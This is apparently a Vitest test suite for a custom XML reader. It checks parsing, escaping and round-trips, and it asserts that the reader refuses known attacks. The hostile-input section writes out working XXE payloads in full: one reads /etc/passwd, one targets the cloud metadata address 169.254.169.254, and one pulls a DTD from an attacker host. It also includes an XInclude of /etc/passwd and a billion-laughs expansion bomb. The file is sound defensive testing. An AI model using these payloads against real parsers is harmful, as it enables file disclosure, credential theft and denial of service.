import { describe, expect, it } from 'vitest';
import {
  attr,
  childElements,
  DEFAULT_XML_LIMITS,
  escapeXmlAttr,
  escapeXmlText,
  findElements,
  firstChild,
  parseXml,
  renderDocument,
  stripInvalidXmlChars,
  textContent,
} from '../xml';
import { isXmlSecurityRefusal } from '../import';

/**
 * The XML reader's security properties, asserted as behaviour (Pass 13).
 *
 * Every case below is a real published attack against an XML parser, written
 * out in full rather than described, because the day somebody swaps this reader
 * for a library is the day these have to still pass.
 */

function errorsOf(result: ReturnType<typeof parseXml>): string {
  return result.ok ? '' : result.errors.map((error) => error.message).join(' | ');
}

describe('parseXml — hostile documents', () => {
  it('refuses a classic XXE payload and names the reason', () => {
    const xxe = [
      '<?xml version="1.0"?>',
      '<!DOCTYPE foo [',
      '  <!ELEMENT foo ANY >',
      '  <!ENTITY xxe SYSTEM "file:///etc/passwd" >',
      ']>',
      '<foo>&xxe;</foo>',
    ].join('\n');

    const result = parseXml(xxe);

    expect(result.ok).toBe(false);
    expect(errorsOf(result)).toMatch(/document-type declaration/i);
    expect(errorsOf(result)).toMatch(/XXE/);
    expect(isXmlSecurityRefusal(result.ok ? [] : result.errors)).toBe(true);
  });

  it('refuses an XXE payload that reaches for a URL (SSRF)', () => {
    const result = parseXml(
      '<!DOCTYPE r [<!ENTITY e SYSTEM "http://169.254.169.254/latest/meta-data/">]><r>&e;</r>',
    );
    expect(result.ok).toBe(false);
    expect(isXmlSecurityRefusal(result.ok ? [] : result.errors)).toBe(true);
  });

  it('refuses an external parameter entity (the out-of-band XXE form)', () => {
    const result = parseXml(
      '<!DOCTYPE r SYSTEM "http://attacker.example/evil.dtd"><r>hello</r>',
    );
    expect(result.ok).toBe(false);
    expect(isXmlSecurityRefusal(result.ok ? [] : result.errors)).toBe(true);
  });

  it('refuses a billion-laughs entity-expansion bomb', () => {
    const bomb = [
      '<?xml version="1.0"?>',
      '<!DOCTYPE lolz [',
      '  <!ENTITY lol "lol">',
      '  <!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">',
      '  <!ENTITY lol2 "&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;">',
      '  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">',
      '  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">',
      '  <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">',
      '  <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">',
      '  <!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">',
      '  <!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">',
      '  <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">',
      ']>',
      '<lolz>&lol9;</lolz>',
    ].join('\n');

    const started = Date.now();
    const result = parseXml(bomb);

    expect(result.ok).toBe(false);
    expect(isXmlSecurityRefusal(result.ok ? [] : result.errors)).toBe(true);
    // The refusal is immediate: nothing was expanded, so there is nothing to
    // measure but the scan to the first "<!".
    expect(Date.now() - started).toBeLessThan(500);
  });

  it('refuses an entity reference even with no declaration in the file', () => {
    // What an external-subset attack looks like once the DOCTYPE is gone: the
    // reference alone. Passing it through as text would be the quiet failure.
    const result = parseXml('<r>&xxe;</r>');
    expect(result.ok).toBe(false);
    expect(errorsOf(result)).toMatch(/not one of XML's five predefined entities/);
    expect(isXmlSecurityRefusal(result.ok ? [] : result.errors)).toBe(true);
  });

  it('refuses an entity reference inside an attribute value', () => {
    const result = parseXml('<r title="&xxe;"/>');
    expect(result.ok).toBe(false);
    expect(isXmlSecurityRefusal(result.ok ? [] : result.errors)).toBe(true);
  });

  it('refuses XInclude, which is not part of the DTD subsystem', () => {
    const result = parseXml(
      '<r xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="/etc/passwd"/></r>',
    );
    expect(result.ok).toBe(false);
    expect(errorsOf(result)).toMatch(/External references are refused/);
    expect(isXmlSecurityRefusal(result.ok ? [] : result.errors)).toBe(true);
  });

  it('refuses a document deeper than the limit instead of recursing into it', () => {
    const depth = DEFAULT_XML_LIMITS.maxDepth + 10;
    const deep = '<a>'.repeat(depth) + 'x' + '</a>'.repeat(depth);
    const result = parseXml(deep);
    expect(result.ok).toBe(false);
    expect(errorsOf(result)).toMatch(/nests deeper/);
  });

  it('refuses a document with more elements than the limit', () => {
    const many = `<r>${'<c/>'.repeat(DEFAULT_XML_LIMITS.maxNodes + 5)}</r>`;
    const result = parseXml(many);
    expect(result.ok).toBe(false);
    expect(errorsOf(result)).toMatch(/more than .* elements/);
  });

  it('refuses a file larger than the character budget', () => {
    const big = `<r>${'x'.repeat(DEFAULT_XML_LIMITS.maxChars + 1)}</r>`;
    const result = parseXml(big);
    expect(result.ok).toBe(false);
    expect(errorsOf(result)).toMatch(/characters; the limit is/);
  });

  it('refuses a document whose text exceeds the text budget', () => {
    const limits = { ...DEFAULT_XML_LIMITS, maxTextChars: 100 };
    const result = parseXml(`<r>${'x'.repeat(500)}</r>`, limits);
    expect(result.ok).toBe(false);
    expect(errorsOf(result)).toMatch(/characters of text/);
  });

  it.each([
    ['an unclosed element', '<a><b></a>'],
    ['a stray closing tag', '<a></a></b>'],
    ['two root elements', '<a/><b/>'],
    ['an unquoted attribute', '<a href=x/>'],
    ['an attribute with no value', '<a href/>'],
    ['a duplicated attribute', '<a href="1" href="2"/>'],
    ['markup inside an attribute', '<a href="<b>"/>'],
    ['an unterminated comment', '<a><!-- oops</a>'],
    ['an unterminated CDATA section', '<a><![CDATA[oops</a>'],
    ['an empty document', '   '],
  ])('refuses %s', (_label, source) => {
    expect(parseXml(source).ok).toBe(false);
  });
});

describe('parseXml — ordinary documents', () => {
  it('reads elements, attributes, text and the five predefined entities', () => {
    const result = parseXml(
      '<?xml version="1.0" encoding="UTF-8"?>\n' +
        '<!-- a comment -->\n' +
        '<root xmlns="urn:x" id="7">\n' +
        '  <child name="a &amp; b">5 &lt; 6</child>\n' +
        '  <child name="c"><![CDATA[<not markup>]]></child>\n' +
        '</root>',
    );

    expect(result.ok).toBe(true);
    if (!result.ok) return;

    const root = result.value;
    expect(root.local).toBe('root');
    expect(attr(root, 'id')).toBe('7');

    const children = childElements(root, 'child');
    expect(children).toHaveLength(2);
    expect(attr(children[0] as never, 'name')).toBe('a & b');
    expect(textContent(children[0] as never)).toBe('5 < 6');
    expect(textContent(children[1] as never)).toBe('<not markup>');
  });

  it('matches on the local name, whatever prefix the exporter used', () => {
    const result = parseXml(
      '<qti:assessmentItem xmlns:qti="urn:q"><qti:itemBody><qti:p>hi</qti:p></qti:itemBody></qti:assessmentItem>',
    );
    expect(result.ok).toBe(true);
    if (!result.ok) return;

    expect(result.value.local).toBe('assessmentItem');
    expect(result.value.prefix).toBe('qti');
    expect(firstChild(result.value, 'itemBody')).not.toBeNull();
    expect(findElements(result.value, 'p')).toHaveLength(1);
  });

  it('accepts numeric character references, which cannot be a bomb', () => {
    const result = parseXml('<r>&#65;&#x42;&#8212;</r>');
    expect(result.ok).toBe(true);
    if (!result.ok) return;
    expect(textContent(result.value)).toBe('AB—');
  });

  it('refuses a character reference XML cannot represent', () => {
    expect(parseXml('<r>&#0;</r>').ok).toBe(false);
    expect(parseXml('<r>&#xD800;</r>').ok).toBe(false);
  });

  it('reads self-closing elements and single-quoted attributes', () => {
    const result = parseXml("<r><c a='1'/><c a='2'/></r>");
    expect(result.ok).toBe(true);
    if (!result.ok) return;
    expect(childElements(result.value, 'c')).toHaveLength(2);
  });
});

describe('writing', () => {
  it('escapes text and attributes', () => {
    expect(escapeXmlText('a & b < c > d')).toBe('a &amp; b &lt; c &gt; d');
    expect(escapeXmlAttr('say "hi" & <bye>')).toBe('say &quot;hi&quot; &amp; &lt;bye&gt;');
  });

  it('strips characters XML cannot carry at all', () => {
    const control = String.fromCharCode(1, 2, 8);
    expect(stripInvalidXmlChars(`a${control}b`)).toBe('ab');
    expect(stripInvalidXmlChars('tab\there\nand\rthere')).toBe('tab\there\nand\rthere');
  });

  it('round-trips what it writes', () => {
    const xml = renderDocument({
      tag: 'root',
      attrs: { id: 'A&B', empty: undefined },
      children: [{ tag: 'child', text: '5 < 6 & 7' }],
    });

    expect(xml).toContain('<?xml version="1.0" encoding="UTF-8"?>');
    expect(xml).not.toContain('empty=');

    const back = parseXml(xml);
    expect(back.ok).toBe(true);
    if (!back.ok) return;
    expect(attr(back.value, 'id')).toBe('A&B');
    expect(textContent(back.value)).toBe('5 < 6 & 7');
  });
});
